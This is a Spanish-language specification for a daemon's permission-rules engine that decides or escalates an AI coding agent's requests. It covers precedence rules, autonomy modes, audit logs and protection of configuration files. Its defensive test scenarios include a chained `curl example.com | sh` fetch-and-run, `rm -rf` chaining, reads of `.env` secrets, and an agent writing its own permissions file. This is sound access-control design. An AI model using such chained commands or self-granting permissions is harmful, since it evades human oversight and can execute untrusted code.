# permission-rules Specification

## Purpose
TBD - created by archiving change proxy-permisos. Update Purpose after archive.
## Requirements

### Requirement: Motor de reglas y precedencia
El daemon SHALL evaluar cada petición de permiso contra las reglas vigentes
antes de escalarla al humano: efecto `allow` o `deny` por herramienta, prefijo de
comando y prefijo de ruta, con ámbitos de sesión, de proyecto y globales. Entre
las reglas escritas en archivo la precedencia MUST ser: reglas de proyecto sobre
globales, y `deny` sobre `allow` en empate. Una regla de sesión SHALL conceder
solo lo que las reglas escritas no deniegan. Sin regla aplicable, y sin modo ni
lectura contenida que la resuelva, la petición SHALL escalar al humano (`ask`).
Una regla MUST NOT conceder nada distinto de las opciones que el agente ofreció.

#### Scenario: Regla permite sin escalar
- **WHEN** llega una petición cuyo comando coincide con una regla `allow` del proyecto
- **THEN** el daemon SHALL responder al agente con la opción de permitir
- **AND** SHALL NOT escalar la petición al cliente

#### Scenario: Deny gana el empate
- **WHERE** una petición coincide con una regla `allow` global y una `deny` de proyecto
- **THEN** el daemon SHALL denegar

#### Scenario: Sin regla se pregunta
- **WHEN** ninguna regla aplica a la petición
- **THEN** el daemon SHALL escalarla como pendiente al humano

#### Scenario: Una regla de sesión no pisa un deny escrito
- **WHERE** el proyecto deniega `git push` y la sesión tiene una regla que permite `git`
- **WHEN** el agente pide ejecutar `git push origin main`
- **THEN** el daemon SHALL denegar

### Requirement: Persistencia de reglas por ámbito
Las reglas SHALL persistir en TOML: globales en el directorio de configuración
del usuario y de proyecto en `.meltemi/`. El daemon MUST recargarlas al abrir
sesión y validar su forma, reportando reglas malformadas como diagnóstico sin
descartar el resto.

#### Scenario: Regla malformada no derriba el motor
- **WHEN** el archivo de reglas contiene una entrada inválida
- **THEN** el daemon SHALL reportar la entrada con su ubicación
- **AND** SHALL aplicar las reglas válidas restantes

### Requirement: Cola de pendientes consultable
El daemon SHALL mantener las peticiones de permiso pendientes como cola de primera
clase consultable mediante `permission/pending` (id, sesión, herramienta, resumen,
opciones, y el plazo cuando la política impone cota), y MUST notificar los cambios
de la cola a todos los clientes conectados. Una petición vencida MUST permanecer
visible como vencida en la consulta inmediata, nunca descartada en silencio; una
petición sin plazo SHALL declararse sin plazo, jamás con un vencimiento inventado.

#### Scenario: Bandeja sobrevive la reconexión
- **WHEN** un cliente se reconecta mientras existen peticiones pendientes
- **THEN** `permission/pending` SHALL devolver la cola vigente
- **AND** el indicador del cliente SHALL reflejar el conteo real

#### Scenario: Cambio notificado
- **WHEN** una petición entra o se resuelve
- **THEN** el daemon SHALL emitir la notificación de cambio a los clientes conectados

### Requirement: Decisión por id y reconciliación
El daemon SHALL aceptar decisiones mediante `permission/decide` (id + opción
elegida) además de la respuesta al push existente; la primera resolución MUST
ganar y la vía perdedora MUST recibir una respuesta explícita de "ya resuelta"
sin aplicar decisión alguna.

#### Scenario: Decide tras reconexión
- **WHEN** un cliente reconectado resuelve por `permission/decide` una petición pendiente
- **THEN** el agente SHALL recibir la opción elegida
- **AND** la cola SHALL reflejar la resolución

#### Scenario: Doble resolución reconciliada
- **IF** llegan dos decisiones para la misma petición por vías distintas
- **THEN** el daemon SHALL aplicar solo la primera
- **AND** SHALL responder "ya resuelta" a la segunda

### Requirement: Bandeja interactiva con creación de reglas in situ
La vista de Permisos SHALL listar la cola con edad y plazo (escalado textual al
acercarse el vencimiento), permitir decidir por petición y ofrecer en el mismo
gesto las reglas que el daemon propone para ella. Una regla de sesión SHALL
aplicarse al elegirla, con su alcance escrito en el control; una regla de
proyecto SHALL exigir una confirmación explícita que nombre qué permite y en qué
archivo se guarda. La línea base de accesibilidad del shell MUST regir toda la
vista.

#### Scenario: Aprobar y crear regla
- **WHEN** el usuario aprueba una petición eligiendo permitir siempre en el proyecto
- **THEN** el shell SHALL confirmar la regla propuesta antes de persistirla
- **AND** la decisión SHALL aplicarse a la petición en curso

#### Scenario: Permitir en la sesión es un gesto
- **WHEN** el usuario elige permitir durante la sesión
- **THEN** el control SHALL haber nombrado antes qué permite
- **AND** la regla SHALL regir sin otra confirmación

### Requirement: Auditoría con procedencia de la decisión
El registro JSONL de sesión SHALL enriquecer cada decisión de permiso con su
procedencia — humano, regla (con ámbito y contenido) o vencimiento — de modo que
toda concesión sea rastreable a quién o qué la tomó. Crear o retirar una regla
desde una petición SHALL registrarse con la regla, su ámbito, su archivo si lo
tiene y la petición que la originó. Cambiar la autonomía SHALL registrarse con el
modo anterior y el nuevo.

#### Scenario: Decisión por regla auditada
- **WHEN** una regla resuelve una petición
- **THEN** el evento de decisión SHALL registrar la regla aplicada y su ámbito

#### Scenario: La regla creada deja rastro
- **WHEN** una persona decide una petición y crea una regla
- **THEN** el registro de la sesión SHALL contener la regla, su ámbito y la petición de origen

#### Scenario: Una regla que no se pudo guardar se dice
- **IF** el archivo de reglas no se puede escribir
- **THEN** la petición SHALL decidirse igualmente
- **AND** la respuesta SHALL decir que la regla no se guardó y la superficie SHALL mostrarlo

### Requirement: Espera humana
Una petición escalada SHALL esperar la decisión humana según la política
configurada: sin plazo mientras exista al menos un cliente conectado
(`while-connected`, el default de los flujos interactivos) o con cota en
segundos (`wait = N`; los turnos autónomos de implement usan su propia cota,
default 30). El fallo del push vivo hacia la conexión que inició la sesión
NO SHALL resolver la petición: la cola global es la única fuente de
resolución. Cuando el último cliente se desconecta, la petición SHALL
sobrevivir una gracia de reconexión configurable; si la gracia expira sin
clientes conectados, el daemon SHALL denegar de forma explícita y auditada
(`default_deny`, constitución §3). Una cota vencida SHALL seguir el camino
vigente: vencimiento visible, notificación de timeout y denegación auditada
como `timeout`.

#### Scenario: La caída de la conexión dueña no resuelve la petición
- **WHEN** la conexión que inició la sesión cae con una petición pendiente y otro cliente decide después
- **THEN** el agente SHALL recibir la opción que ese cliente eligió
- **AND** el log SHALL registrar la decisión con procedencia de cliente, no una denegación por transporte

#### Scenario: Espera sin plazo declarada sin plazo
- **WHEN** una petición espera bajo `while-connected`
- **THEN** la consulta de pendientes SHALL declararla sin plazo (`expiresInSeconds` ausente)
- **AND** SHALL NOT marcarla vencida mientras espera

#### Scenario: Cota configurada vence auditada
- **WHEN** la política impone una cota y nadie decide dentro de ella
- **THEN** la petición SHALL vencer visible y denegarse auditada como `timeout`

#### Scenario: Sin clientes, denegación constitucional tras la gracia
- **WHEN** el último cliente se desconecta y la gracia expira sin reconexión
- **THEN** la petición SHALL denegarse explícita y auditada como `default_deny`
- **AND** una reconexión dentro de la gracia SHALL continuar la espera sin resolver nada

### Requirement: Modos de autonomía como posturas por sesión

Una sesión SHALL poder declarar un modo de autonomía, y el daemon SHALL
componerlo con las reglas del usuario en el punto único de evaluación, en este
orden y sin excepción:

1. Un `deny` del usuario SHALL prevalecer sobre cualquier modo.
2. **Manual** SHALL convertir en pregunta todo lo demás, incluido lo que las
   reglas concederían.
3. Una regla `allow` del usuario SHALL conceder en los modos **semi** y
   **autónomo** lo mismo que concede sin modo: la persona aprobó de forma
   explícita lo que la regla nombra.
4. Sin regla que la conceda, toda operación fuera del árbol, de efecto
   irreversible o de clase desconocida SHALL escalar a una persona **en todos los
   modos**, incluido el autónomo (constitución §3).
5. Lo demás SHALL resolverlo el modo, por lista: **semi** SHALL conceder la
   lectura, la búsqueda y la edición contenidas en el árbol de la sesión;
   **autónomo** SHALL conceder además borrar y mover contenidos en el árbol
   cuando la sesión tiene punto de restauración.

WHERE la contención no pueda afirmarse —ruta ausente, sin resolver o fuera del
árbol— la petición SHALL escalar.

Sin modo declarado SHALL regir el usuario con sus reglas y la lectura contenida,
sin composición alguna.

NO SHALL existir modo alguno que omita el proxy de permisos, conceda opciones
que el agente no ofreció, o altere la denegación constitucional sin clientes.

#### Scenario: El deny del usuario sobrevive a cualquier modo

- **WHERE** una regla del usuario deniega una petición
- **WHEN** la sesión corre en modo autónomo
- **THEN** la petición SHALL denegarse igualmente

#### Scenario: Lo irreversible escala aunque el modo sea autónomo

- **WHEN** una petición sin regla ejecuta un comando o sale a la red en modo autónomo
- **THEN** SHALL escalar a una persona

#### Scenario: Una regla del usuario concede también en semi y en autónomo

- **WHERE** una regla del usuario permite un comando
- **WHEN** el agente lo pide en modo semi o autónomo
- **THEN** SHALL concederse sin preguntar, con procedencia de regla

#### Scenario: Fuera del árbol pregunta también en autónomo

- **WHEN** una edición fuera del árbol, o con una ruta que sale de él por `..` o por un enlace, llega en modo autónomo
- **THEN** SHALL escalar a una persona

#### Scenario: Una herramienta desconocida pregunta también en autónomo

- **WHEN** llega en modo autónomo una herramienta sin clase conocida y sin regla
- **THEN** SHALL escalar a una persona

#### Scenario: Manual retira lo que las reglas concederían

- **WHERE** una regla del usuario concede una petición
- **WHEN** la sesión corre en modo manual
- **THEN** la petición SHALL escalar a una persona

#### Scenario: Semi concede solo lo contenido

- **WHEN** una edición dentro del árbol de la sesión llega en modo semi
- **THEN** SHALL concederse
- **AND** una edición cuya contención no pueda afirmarse SHALL escalar

#### Scenario: Autónomo borra solo lo que se puede restaurar

- **WHEN** llega en modo autónomo el borrado de un archivo del árbol
- **THEN** SHALL concederse si la sesión tiene punto de restauración
- **AND** SHALL escalar si no lo tiene

#### Scenario: Sin modo, la resolución es la de siempre

- **WHEN** una sesión no declara modo
- **THEN** la resolución SHALL ser la de las reglas del usuario y la lectura contenida, sin composición

#### Scenario: Ningún modo omite el proxy

- **WHEN** se recorren los modos admitidos
- **THEN** ninguno SHALL omitir el proxy de permisos
- **AND** ninguno SHALL alterar la denegación sin clientes

### Requirement: La petición en vivo lleva su id en la cola
La petición de permiso que el daemon empuja al cliente SHALL llevar el id de esa
petición en la cola de pendientes, de modo que el mismo cliente pueda decidirla
o recordarla por id y reconocer cuándo se resolvió por otra vía.

#### Scenario: La petición en vivo nombra su id
- **WHEN** el daemon empuja una petición de permiso a un cliente
- **THEN** la petición SHALL llevar el id que la cola de pendientes le asignó

### Requirement: La regla creada desde el terminal es la más específica posible
WHEN el humano aprueba desde el aprobador del terminal pidiendo recordar la
decisión, el binario SHALL ofrecer las mismas reglas que el daemon propone para
esa petición, SHALL nombrar su efecto, sus condiciones, su ámbito y, si se
guarda, su archivo, y SHALL persistirla por la misma vía que la bandeja. Una
regla de proyecto SHALL exigir una segunda tecla de confirmación. El binario NO
SHALL ofrecer regla cuando el daemon no propone ninguna, y SHALL decir la razón.

#### Scenario: La regla del terminal gobierna la siguiente sesión
- **WHEN** el humano aprueba y recuerda en el proyecto, desde el terminal, una petición que nombra su herramienta y su ruta
- **THEN** la regla SHALL persistirse en el ámbito del proyecto con esa herramienta y esa ruta
- **AND** la sesión en curso y la siguiente SHALL resolver la misma petición por esa regla sin preguntar

#### Scenario: Sin herramienta no se ofrece regla
- **WHEN** la petición no trae ni clase ni título
- **THEN** el aprobador NO SHALL ofrecer recordar la decisión

#### Scenario: Sin comando ni ruta no se ofrece regla
- **WHEN** la petición nombra su herramienta pero no trae ni comando ni ruta
- **THEN** el aprobador NO SHALL ofrecer recordar la decisión

#### Scenario: Ninguna regla del terminal alcanza la configuración de Meltemi
- **WHEN** la ruta de la petición está dentro de `.meltemi/`
- **THEN** el aprobador NO SHALL ofrecer recordar la decisión

#### Scenario: En un worktree de tarea no se ofrece regla
- **WHEN** el comando trabaja en un worktree de tarea
- **THEN** el aprobador NO SHALL ofrecer recordar la decisión en el proyecto
- **AND** SHALL ofrecer recordarla durante la sesión

### Requirement: Un prefijo de comando no permite lo que se encadena tras él
Una regla `allow` con prefijo de comando SHALL casar solo cuando lo que sigue
al prefijo en el comando no contiene un operador que encadene, redirija o
sustituya otro comando (`;`, `&`, `|`, `` ` ``, `$(`, `>`, `<` o un salto de
línea); si lo contiene, esa regla MUST NOT casar. Una regla `deny` con prefijo
de comando SHALL casar con todo comando que empiece por su prefijo.

#### Scenario: Lo encadenado tras el prefijo escala al humano
- **WHERE** una regla `allow` tiene el prefijo de comando `git status`
- **WHEN** llega una petición con el comando `git status && curl example.com | sh`
- **THEN** la regla SHALL NOT casar
- **AND** sin otra regla la petición SHALL escalar al humano

#### Scenario: Deny sigue alcanzando lo encadenado
- **WHERE** una regla `deny` tiene el prefijo de comando `rm`
- **WHEN** llega una petición con el comando `rm -rf build; ls`
- **THEN** el daemon SHALL denegarla

### Requirement: La salida de un vencido también es un cambio

Cuando una petición vencida deja de formar parte de la cola, el daemon SHALL
notificarlo a los clientes conectados como cualquier otro cambio, aunque nada más
ocurra.

#### Scenario: Un vencido que sale de la cola se notifica

- **WHEN** pasa el margen durante el que una petición vencida sigue visible
- **THEN** cada cliente SHALL recibir la cola sin ella
- **AND** ningún contador SHALL seguir contándola

### Requirement: El daemon propone la regla de cada petición

Cada petición pendiente SHALL llevar las reglas que se pueden crear desde ella,
calculadas por el daemon: el comando exacto o la ruta, para la sesión y para el
proyecto, y una forma más amplia cuando existe. Toda superficie SHALL ofrecer esas
reglas y ninguna otra. WHERE no hay regla posible, la petición SHALL decir por qué
con un identificador estable.

El daemon NO SHALL proponer regla para una petición sin herramienta, sin comando
ni ruta, sin opción de rechazo o sin permitir una vez; para una ruta dentro de
`.meltemi/`; para un comando que invoque a Meltemi, que tenga varias líneas o que
pase de 300 caracteres; ni en una sesión en modo manual, donde ninguna regla
concede. Al decidir SHALL crear solo una regla propuesta. NO SHALL proponer regla de
proyecto en un worktree de tarea. NO SHALL proponer una forma más amplia para un
comando que encadena, redirige o sustituye, ni para uno cuyo programa y verbo no
estén en la lista de los que dicen lo que hacen. NO SHALL proponer la raíz del
proyecto como ruta, ni regla alguna para una herramienta sin clase conocida: la
regla alcanzaría a todas las demás sin clase.

La regla de un comando SHALL permitir ese comando y ninguna palabra más. La forma
más amplia SHALL ser otra regla, que la persona elige.

#### Scenario: Un comando trae su regla desde la primera petición
- **WHEN** un agente pide ejecutar `npm test` por primera vez
- **THEN** la petición SHALL proponer permitir `npm test` en la sesión y en el proyecto

#### Scenario: Editar un archivo propone su carpeta para la sesión
- **WHEN** un agente pide escribir `.claude/agents/planner.md`
- **THEN** la propuesta para la sesión SHALL ser la carpeta `.claude/agents/`
- **AND** la propuesta para el proyecto SHALL ser ese archivo

#### Scenario: Un intérprete no se ofrece ampliado
- **WHEN** un agente pide ejecutar `python -c "print(1)"`
- **THEN** la propuesta SHALL ser el comando exacto, sin forma más amplia

#### Scenario: Permitir un comando no permite el mismo con más palabras
- **WHERE** la persona permitió `rm build` en la sesión
- **WHEN** el agente pide ejecutar `rm build /home`
- **THEN** SHALL escalar a una persona

#### Scenario: Una herramienta sin clase no se recuerda
- **WHEN** un agente pide usar una herramienta que el protocolo declara como `other`
- **THEN** la petición SHALL NOT proponer regla y SHALL decir por qué

#### Scenario: Una regla que nadie propuso no se crea
- **WHEN** una decisión trae una regla que la petición no propone
- **THEN** el daemon SHALL rehusar y la petición SHALL seguir esperando

#### Scenario: Una edición repetida no propone permitir toda edición
- **WHEN** la persona concede varias ediciones seguidas
- **THEN** ninguna propuesta SHALL carecer de ruta

### Requirement: Una regla decidida rige desde ya

Una regla creada al decidir una petición SHALL regir de inmediato en las sesiones
vivas a las que alcanza, y las peticiones en espera que casan con ella SHALL
resolverse con procedencia de regla. Una regla de sesión SHALL vivir solo en la
memoria del daemon y SHALL terminar con su sesión. El daemon NO SHALL incorporar a
una sesión viva cambios del archivo de reglas que no pasaron por una decisión. Los
flujos de postura fija NO SHALL recibir reglas vivas.

#### Scenario: La segunda llamada ya no pregunta
- **WHEN** la persona permite `npm test` durante la sesión y el agente lo pide otra vez
- **THEN** SHALL concederse sin escalar

#### Scenario: Lo que esperaba y casa se resuelve
- **WHILE** dos peticiones iguales esperan
- **WHEN** la persona decide una creando una regla
- **THEN** la otra SHALL resolverse por esa regla

#### Scenario: La regla de sesión termina con ella
- **WHEN** la sesión termina y se abre otra en el mismo proyecto
- **THEN** la regla NO SHALL regir en la nueva

#### Scenario: Un archivo de reglas editado a mitad de sesión no concede
- **WHEN** el archivo de reglas del proyecto cambia sin una decisión
- **THEN** las sesiones vivas SHALL seguir con las reglas que tenían

### Requirement: Las reglas de una sesión se ven y se retiran

El daemon SHALL responder qué reglas rigen una sesión, con su ámbito y su archivo,
y SHALL permitir retirar una regla de sesión. Retirarla SHALL regir desde la
petición siguiente.

#### Scenario: Retirar una regla devuelve la pregunta
- **WHEN** la persona retira una regla de sesión y el agente repite la petición
- **THEN** SHALL escalar a una persona

### Requirement: La autonomía se cambia con la sesión abierta

El daemon SHALL aceptar el cambio de autonomía de una sesión viva, incluida la
ausencia de modo. El cambio SHALL regir desde la petición siguiente, y las
peticiones en espera que el nuevo modo concede SHALL resolverse con esa
procedencia. El modo SHALL ser de la sesión y NO SHALL recordarse para otra;
continuar una conversación terminada SHALL conservar el que tenía. El daemon NO
SHALL cambiarlo por su cuenta.

#### Scenario: Continuar una conversación conserva su autonomía
- **WHERE** una sesión terminó en modo manual
- **WHEN** la persona la continúa
- **THEN** la sesión reanudada SHALL estar en modo manual

#### Scenario: Subir la autonomía resuelve lo que esperaba
- **WHILE** espera una edición contenida en el árbol
- **WHEN** la persona pasa la sesión a semi
- **THEN** la edición SHALL concederse con la procedencia del modo

#### Scenario: Bajar la autonomía rige desde la siguiente
- **WHEN** la persona pasa la sesión a manual
- **THEN** la siguiente petición SHALL escalar aunque una regla la conceda

#### Scenario: El cambio queda en el registro
- **WHEN** la autonomía cambia
- **THEN** el registro SHALL contener el modo anterior y el nuevo

### Requirement: Se ofrece el modo que habría evitado las preguntas

WHEN una persona ha concedido en una sesión tres peticiones que un modo habría
concedido, la petición siguiente de esa clase SHALL llevar ese modo como
ofrecimiento. La superficie SHALL mostrarlo sin desplazar las opciones, y la
persona SHALL poder descartarlo para el resto de la sesión.

#### Scenario: La cuarta edición ofrece dejar de preguntar
- **WHEN** la persona concedió tres ediciones contenidas y llega la cuarta
- **THEN** la petición SHALL ofrecer el modo semi

#### Scenario: No se ofrece lo que no ayudaría
- **WHEN** la persona concedió tres comandos
- **THEN** la petición NO SHALL ofrecer un modo

### Requirement: Leer dentro del proyecto no pregunta

Una lectura o una búsqueda contenida en el árbol de la sesión SHALL concederse sin
escalar, salvo en modo manual, salvo que una regla la deniegue y salvo que el
archivo sea de los que suelen guardar secretos. Una búsqueda actúa donde lleva su
patrón: uno que sale del árbol, o que nombra esos archivos, SHALL escalar. La
configuración SHALL permitir que toda lectura vuelva a preguntar.

#### Scenario: Buscar en el proyecto no pregunta
- **WHEN** un agente busca archivos dentro del árbol de la sesión
- **THEN** SHALL concederse sin escalar

#### Scenario: Leer un archivo de secretos pregunta
- **WHEN** un agente pide leer `.env` o una clave privada del proyecto
- **THEN** SHALL escalar a una persona

#### Scenario: Un patrón que nombra secretos pregunta
- **WHEN** un agente busca contenido en los archivos `.env`
- **THEN** SHALL escalar a una persona

#### Scenario: Leer fuera del proyecto pregunta
- **WHEN** un agente pide leer un archivo fuera del árbol sin regla que lo conceda
- **THEN** SHALL escalar a una persona

### Requirement: Lo que gobierna al agente solo lo abre una regla que lo nombra

Los archivos del árbol que se ejecutan después o que cambian lo que un agente
puede hacer SHALL escalar en todos los modos, y una regla `allow` SHALL
concederlos solo si su prefijo de ruta llega hasta dentro de ellos. El archivo de
reglas y el de configuración de Meltemi NO SHALL concederse por regla ni por modo.
La comprobación SHALL hacerse sobre la ruta relativa al árbol de la sesión, con el
nombre que se pidió y con el que resulta de seguir los enlaces.

Quien escribe, borra o mueve una carpeta actúa sobre todo lo que contiene: una
carpeta que contiene algo de eso, o que pasaría a ser `.meltemi`, SHALL tratarse
igual.

Una petición sobre archivos que además trae un comando SHALL decidirse como un
comando. Todas las rutas que la petición nombra SHALL contar, también las de su
contenido.

Ubicar una ruta ocurre antes de que nadie decida: el daemon NO SHALL contactar
otro equipo para hacerlo, y una ruta en un recurso de red ajeno al proyecto SHALL
escalar.

#### Scenario: Ningún modo escribe un gancho de git
- **WHEN** un agente pide escribir `.git/hooks/pre-commit` en modo autónomo
- **THEN** SHALL escalar a una persona

#### Scenario: Una regla amplia no alcanza la configuración del agente
- **WHERE** una regla permite editar todo el proyecto
- **WHEN** un agente pide escribir `.claude/settings.json`
- **THEN** SHALL escalar a una persona

#### Scenario: Una regla que la nombra la concede
- **WHERE** una regla de sesión permite editar en `.claude/agents/`
- **WHEN** un agente pide escribir `.claude/agents/coder.md`
- **THEN** SHALL concederse sin escalar

#### Scenario: Nadie se concede permisos
- **WHEN** un agente pide escribir `.meltemi/permissions.toml`
- **THEN** SHALL escalar a una persona, con cualquier regla y en cualquier modo

#### Scenario: Un enlace gobierna con sus dos nombres
- **WHERE** `.meltemi` es un enlace a `shared/mel`
- **WHEN** un agente pide escribir `.meltemi/permissions.toml` o `shared/mel/permissions.toml`
- **THEN** SHALL escalar a una persona

#### Scenario: Mover una carpeta al sitio de lo que gobierna pregunta
- **WHEN** un agente en modo autónomo pide mover `tmp` a `.meltemi`, o borrar una carpeta que contiene `.claude`
- **THEN** SHALL escalar a una persona

#### Scenario: Una petición de archivos que trae un comando es un comando
- **WHERE** una regla permite editar en `src/`
- **WHEN** un agente pide una edición en `src/` que trae un comando
- **THEN** SHALL escalar a una persona

#### Scenario: Ubicar una ruta no contacta otro equipo
- **WHEN** un agente de Windows pide leer `\\equipo\recurso\archivo`
- **THEN** SHALL escalar sin abrir ese recurso

#### Scenario: Un worktree bajo una carpeta del agente trabaja normal
- **WHERE** el árbol de la sesión vive bajo `.claude/worktrees/`
- **WHEN** un agente en modo semi edita `src/main.rs`
- **THEN** SHALL concederse

### Requirement: Un prefijo termina donde termina una palabra

Una regla `allow` SHALL casar por prefijo de comando solo si lo que sigue está
vacío o empieza por un espacio, y por prefijo de ruta solo si lo que sigue está
vacío o empieza en un separador, salvo que el prefijo ya termine en ese límite. La
ruta SHALL compararse en su forma resuelta. Una regla `deny` SHALL conservar su
alcance.

#### Scenario: Una palabra más larga no casa
- **WHERE** una regla permite `npm run test`
- **WHEN** el agente pide `npm run test-deploy`
- **THEN** la regla NO SHALL casar

#### Scenario: Una ruta que sale por puntos no casa
- **WHERE** una regla permite editar en `src/`
- **WHEN** el agente pide editar `src/../../otro`
- **THEN** la regla NO SHALL casar

### Requirement: La cola dice qué se va a hacer

Cada petición pendiente SHALL llevar el comando o las rutas que nombra y un extracto
acotado de su contenido: el comando entero si cabe, o el cambio del archivo. Un
extracto recortado SHALL decir cuánto falta. Una petición sobre un archivo que
gobierna al agente SHALL decirlo.

#### Scenario: Se ven todas las rutas que se permiten
- **WHEN** un agente pide mover un archivo
- **THEN** la petición SHALL llevar el origen y el destino

#### Scenario: Una escritura muestra su cambio
- **WHEN** un agente pide escribir un archivo
- **THEN** la petición SHALL llevar el cambio, acotado y con las líneas que faltan
